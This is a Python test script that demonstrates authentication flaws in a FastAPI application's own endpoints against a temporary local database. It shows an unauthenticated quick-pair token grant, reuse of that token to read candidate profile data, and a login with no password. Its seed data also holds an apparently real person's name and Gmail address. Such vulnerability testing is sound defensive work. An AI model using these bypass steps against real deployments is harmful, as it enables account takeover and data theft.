import os
import tempfile
import time
from sqlalchemy.orm import sessionmaker
from fastapi.testclient import TestClient

from api.db import create_app_engine, Base, get_db
from api.models import UserModel
from api.main import app

def test_vulnerabilities():
    temp_dir = tempfile.mkdtemp()
    temp_db = os.path.join(temp_dir, "test_item_a.db").replace("\\", "/")
    engine = create_app_engine(f"sqlite:///{temp_db}")
    Base.metadata.create_all(bind=engine)
    TestingSessionLocal = sessionmaker(bind=engine)

    def override_get_db():
        with TestingSessionLocal() as s:
            yield s

    app.dependency_overrides[get_db] = override_get_db

    # Seed User A (Alice / Sumed) and User B (Victim)
    with TestingSessionLocal() as db:
        user_victim = UserModel(
            id="usr_victim_999",
            email="sumedchalakh528@gmail.com",
            name="Sumed Chalakh",
            role="user",
            created_at="2026-01-01T00:00:00Z",
            entitlements=["free", "pro"],
            password_hash="fakehash"
        )
        user_newest = UserModel(
            id="usr_newest_888",
            email="victim_newest@example.com",
            name="Victim Newest",
            role="user",
            created_at="2026-02-01T00:00:00Z",
            entitlements=["free"],
            password_hash="fakehash"
        )
        db.add_all([user_victim, user_newest])
        db.commit()

    # Monkeypatch SessionLocal in extension.py and database.py to use our temp DB engine
    import api.extension as ext_mod
    import api.database as db_mod
    orig_sl = ext_mod.SessionLocal
    orig_db_sl = db_mod.SessionLocal
    ext_mod.SessionLocal = TestingSessionLocal
    db_mod.SessionLocal = TestingSessionLocal

    try:
        client = TestClient(app)

        # TEST 1: Unauthenticated call to /api/v3/extension/quick-pair
        resp = client.post("/api/v3/extension/quick-pair")
        print("TEST 1 - Quick-pair unauthenticated status:", resp.status_code)
        print("TEST 1 - Quick-pair response data:", resp.json())
        token = resp.json().get("token")
        paired_user_id = resp.json().get("user", {}).get("id")
        print(f"TEST 1 - EXPLOIT PROOF: Token granted for user '{paired_user_id}' with ZERO auth!")

        # TEST 2: Use this unauthenticated token to access /candidate-profile
        resp_profile = client.get(
            "/api/v3/extension/candidate-profile",
            headers={"X-Extension-Token": token}
        )
        print("TEST 2 - /candidate-profile status with stolen token:", resp_profile.status_code)
        print("TEST 2 - /candidate-profile data returned:", resp_profile.json())

        # TEST 3: Login without password using default demo123
        import api.auth as auth_mod
        # Create a user with password_hash of 'demo123'
        from api.security import hash_password
        auth_mod.users_db["target@test.com"] = {
            "id": "usr_target_777",
            "email": "target@test.com",
            "name": "Target Account",
            "role": "user",
            "created_at": "2026-01-01T00:00:00Z",
            "entitlements": ["free"],
            "password_hash": hash_password("demo123")
        }
        # Client posts {"email": "target@test.com"} without password
        resp_login = client.post("/api/auth/login", json={"email": "target@test.com"})
        print("TEST 3 - Login without password status:", resp_login.status_code)
        print("TEST 3 - Login response status:", resp_login.json().get("status"))
        if resp_login.status_code == 200:
            print("TEST 3 - EXPLOIT PROOF: Logged in with NO password provided!")

    finally:
        ext_mod.SessionLocal = orig_sl
        db_mod.SessionLocal = orig_db_sl
        app.dependency_overrides.pop(get_db, None)

if __name__ == "__main__":
    test_vulnerabilities()
